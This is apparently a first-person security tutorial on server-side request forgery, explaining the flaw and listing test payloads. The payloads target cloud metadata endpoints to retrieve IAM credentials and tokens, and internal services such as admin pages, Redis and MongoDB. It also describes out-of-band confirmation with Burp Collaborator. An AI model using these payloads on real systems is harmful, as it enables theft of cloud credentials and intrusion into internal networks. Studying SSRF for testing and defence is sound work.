# SSRF (Server-Side Request Forgery)

## Introduction to SSRF Vulnerabilities

SSRF happens when a server makes an HTTP request to a URL that I control. Instead of the request coming from my browser, it comes from the server itself — which means it can reach internal services, cloud metadata endpoints, and other resources that are unreachable from the outside.

### Why SSRF is critical

- **Cloud metadata** — on AWS, `http://169.254.169.254/latest/meta-data/` returns IAM credentials, instance details, and more. Accessible only from within the instance.
- **Internal network access** — reach services like Redis, Elasticsearch, internal APIs that have no public exposure
- **Port scanning** — probe the internal network from inside
- **Authentication bypass** — some internal services trust requests from localhost

---

## Theory Behind SSRF Vulnerabilities & Their Impact

### How SSRF typically exists

Any feature where the server fetches a URL based on user input:

```
URL preview / link unfurling
PDF/screenshot generation
Webhook configuration
Image import from URL
File import from URL
API proxies
```

### The AWS metadata endpoint

Every EC2 instance can reach:

```
http://169.254.169.254/latest/meta-data/
```

This returns IAM credentials, security groups, instance ID, AMI ID, and more. If I can make the server fetch this URL — it returns cloud credentials.

```
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
→ Returns:
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "...",
  "Expiration": "..."
}
```

These credentials can be used with AWS CLI to access S3 buckets, EC2, Lambda, and other services.

---

## Discovering a Basic SSRF Vulnerability

### Identifying SSRF candidates

Parameters that accept URLs or domain names:

```
?url=https://example.com
?fetch=https://example.com
?redirect=https://example.com
?webhook=https://example.com
?image=https://example.com/photo.jpg
?import=https://example.com/data.csv
?callback=https://example.com
?next=https://example.com
```

### Basic test — Burp Collaborator

```
1. Open Burp Collaborator → copy payload URL (xxxx.burpcollaborator.net)
2. Inject it as the URL parameter:
   ?url=http://xxxx.burpcollaborator.net
3. Send the request
4. Check Burp Collaborator for incoming DNS/HTTP interactions
```

If an HTTP request or DNS lookup arrives from the target server — SSRF confirmed.

### Quick test with requestbin

```
1. Create a bin at https://pipedream.com or https://webhook.site
2. Submit the bin URL as the target parameter
3. Check if a request arrives
```

---

## Accessing Private (Admin) Resources Using an SSRF Vulnerability

### Cloud metadata

```
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
?url=http://169.254.169.254/latest/user-data/

# GCP metadata
?url=http://metadata.google.internal/computeMetadata/v1/
?url=http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token

# Azure metadata
?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### Internal services

```
?url=http://localhost/admin
?url=http://127.0.0.1/admin
?url=http://127.0.0.1:8080/internal-api
?url=http://192.168.1.1/         → router admin
?url=http://10.0.0.1/            → internal network
?url=http://localhost:6379/      → Redis (no auth by default)
?url=http://localhost:9200/      → Elasticsearch
?url=http://localhost:27017/     → MongoDB
```

---


_@kayShahbaaz (kayn0x)_
